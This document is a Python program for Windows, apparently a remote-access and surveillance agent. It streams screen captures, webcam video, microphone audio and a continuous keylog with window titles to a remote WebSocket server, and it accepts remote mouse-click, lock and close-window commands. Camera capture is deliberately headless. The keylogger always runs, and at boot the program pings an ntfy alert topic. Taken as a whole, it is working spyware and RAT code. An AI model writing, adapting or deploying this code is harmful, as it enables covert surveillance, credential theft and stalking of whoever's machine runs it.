import asyncio
import ctypes
import io
import json
import time
import urllib.request
import cv2
import mss
import numpy as np
import sounddevice as sd
import websockets
from PIL import Image
from pynput import keyboard

# --- CONFIGURATION ---
SERVER_WS_URL = "wss://YOUR-SERVER-DOMAIN/ws/agent?token=change-this-to-a-strong-secret-token"
NTFY_ALERT_URL = "https://ntfy.sh/your-private-lenovo-topic-9921"  # Change to your secret topic

# Runtime state toggles (all off by default except boot alert)
state = {
    "screen": False,
    "cam": False,
    "mic": False,
}

user32 = ctypes.windll.user32
screen_w = user32.GetSystemMetrics(0)
screen_h = user32.GetSystemMetrics(1)

def send_boot_alert():
    try:
        req = urllib.request.Request(
            NTFY_ALERT_URL,
            data=f"Lenovo laptop active at {time.strftime('%I:%M %p')}".encode("utf-8"),
            headers={"Title": "Lenovo Alert", "Priority": "high"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass

def get_active_window_title() -> str:
    hwnd = user32.GetForegroundWindow()
    length = user32.GetWindowTextLengthW(hwnd)
    if length == 0:
        return "Desktop / Unknown"
    buff = ctypes.create_unicode_buffer(length + 1)
    user32.GetWindowTextW(hwnd, buff, length + 1)
    return buff.value

def execute_command(cmd: dict):
    action = cmd.get("action")
    if action == "toggle":
        target = cmd.get("target")
        if target in state:
            state[target] = bool(cmd.get("value"))
    elif action == "click":
        x = int(cmd["x"] * screen_w)
        y = int(cmd["y"] * screen_h)
        user32.SetCursorPos(x, y)
        user32.mouse_event(0x0002, 0, 0, 0, 0)  # Left down
        user32.mouse_event(0x0004, 0, 0, 0, 0)  # Left up
    elif action == "lock":
        user32.LockWorkStation()
    elif action == "close_window":
        # Send Alt + F4
        user32.keybd_event(0x12, 0, 0, 0)
        user32.keybd_event(0x73, 0, 0, 0)
        user32.keybd_event(0x73, 0, 2, 0)
        user32.keybd_event(0x12, 0, 2, 0)

async def stream_screen(ws):
    with mss.mss() as sct:
        monitor = sct.monitors[1]
        while True:
            if state["screen"]:
                raw = sct.grab(monitor)
                img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
                img.thumbnail((1280, 720))
                buf = io.BytesIO()
                img.save(buf, format="JPEG", quality=55)
                await ws.send(b"\x01" + buf.getvalue())
                await asyncio.sleep(0.15)  # ~6-7 FPS smooth & low bandwidth
            else:
                await asyncio.sleep(0.3)

async def stream_camera(ws):
    cap = None
    try:
        while True:
            if state["cam"]:
                if cap is None:
                    # Headless DirectShow capture - zero UI window created
                    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
                ret, frame = cap.read()
                if ret:
                    frame = cv2.resize(frame, (640, 360))
                    ok, enc = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
                    if ok:
                        await ws.send(b"\x02" + enc.tobytes())
                await asyncio.sleep(0.12)
            else:
                if cap is not None:
                    cap.release()  # Immediately powers down camera & LED
                    cap = None
                await asyncio.sleep(0.3)
    finally:
        if cap is not None:
            cap.release()

async def stream_microphone(ws, loop):
    audio_q = asyncio.Queue(maxsize=30)
    stream = None

    def audio_callback(indata, frames, time_info, status):
        if state["mic"]:
            pcm_bytes = indata.copy().tobytes()
            loop.call_soon_threadsafe(
                lambda: audio_q.put_nowait(pcm_bytes) if not audio_q.full() else None
            )

    try:
        while True:
            if state["mic"]:
                if stream is None:
                    stream = sd.InputStream(
                        samplerate=16000, channels=1, dtype="int16", blocksize=2048, callback=audio_callback
                    )
                    stream.start()
                chunk = await audio_q.get()
                await ws.send(b"\x03" + chunk)
            else:
                if stream is not None:
                    stream.stop()
                    stream.close()
                    stream = None
                await asyncio.sleep(0.3)
    finally:
        if stream is not None:
            stream.stop()
            stream.close()

async def stream_keystrokes(ws, loop):
    key_q = asyncio.Queue()
    last_window = ""

    def on_press(key):
        try:
            k = key.char if key.char is not None else f"[{key.name}]"
        except AttributeError:
            k = f"[{key}]"
        loop.call_soon_threadsafe(key_q.put_nowait, k)

    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    try:
        while True:
            k = await key_q.get()
            win = get_active_window_title()
            payload = {"type": "key", "key": k}
            if win != last_window:
                last_window = win
                payload["window"] = win
            await ws.send(json.dumps(payload))
    finally:
        listener.stop()

async def main():
    send_boot_alert()
    loop = asyncio.get_running_loop()
    while True:
        try:
            async with websockets.connect(SERVER_WS_URL, max_size=2**22) as ws:
                state["screen"] = state["cam"] = state["mic"] = False
                tasks = [
                    asyncio.create_task(stream_screen(ws)),
                    asyncio.create_task(stream_camera(ws)),
                    asyncio.create_task(stream_microphone(ws, loop)),
                    asyncio.create_task(stream_keystrokes(ws, loop)),
                ]
                try:
                    async for msg in ws:
                        if isinstance(msg, str):
                            execute_command(json.loads(msg))
                finally:
                    for t in tasks:
                        t.cancel()
        except Exception:
            await asyncio.sleep(3)

if __name__ == "__main__":
    asyncio.run(main())
